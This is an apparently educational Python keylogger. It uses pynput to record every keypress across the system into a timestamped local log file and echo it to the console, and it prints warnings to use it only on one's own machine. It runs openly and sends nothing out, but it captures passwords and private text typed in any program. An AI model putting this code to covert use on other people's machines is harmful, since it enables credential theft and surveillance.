from pynput import keyboard
import logging
from datetime import datetime
import os
import signal
import sys
import threading

log_dir = "logs" # Configure logging
if not os.path.exists(log_dir):
    os.makedirs(log_dir)

log_file = os.path.join(log_dir, f"keylog_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt")

logging.basicConfig( # Set up logging format
    filename=log_file,
    level=logging.DEBUG,
    format='%(asctime)s - %(message)s'
)

print(f"Educational Keylogger started. Logging to: {log_file}")
print("Press Ctrl+C in this console to stop the keylogger.\n")
print("=" * 60)
print("REMINDER: This is for educational purposes only!")
print("Only use on your own system with full awareness.")
print("=" * 60)

# Global variables
listener = None
stop_event = threading.Event()

def on_press(key): # Callback function triggered when a key is pressed. Logs the key to the file.
    try:
        # Log alphanumeric keys
        logging.info(f'{key.char}')
        print(f'{key.char}', end='', flush=True)
    except AttributeError:
        # Log special keys (like shift, ctrl, etc.)
        logging.info(f'{key}')
        print(f'\n{key}')

def on_release(key): # Callback function triggered when a key is released. Does not stop on any key - only Ctrl+C in console stops execution.
    pass


def signal_handler(sig, frame):
    global listener, stop_event
    print("\n\nCtrl+C detected in console. Stopping keylogger...")
    stop_event.set()
    if listener:
        listener.stop()
    print(f"Keylogger stopped. Log saved to: {log_file}")
    sys.exit(0)


def main(): # Main function to start the keylogger listener.
    global listener, stop_event    
    signal.signal(signal.SIGINT, signal_handler) # Set up signal handler for Ctrl+C in console
    
    # Create and start the keyboard listener | suppress=False ensures Ctrl+C pressed elsewhere is logged but doesn't stop the script
    listener = keyboard.Listener(
        on_press=on_press,
        on_release=on_release,
        suppress=False
    )
    listener.start()
    
    # Keep main thread alive to receive signals. This allows Ctrl+C in console to trigger the signal handler
    try:
        while not stop_event.is_set():
            stop_event.wait(0.1)
    except KeyboardInterrupt: # Fallback in case signal handler doesn't trigger        
        print("\n\nKeyboardInterrupt caught. Stopping keylogger...")
        if listener:
            listener.stop()
    
    print(f"\nKeylogger stopped. Log saved to: {log_file}")


if __name__ == "__main__":
    main()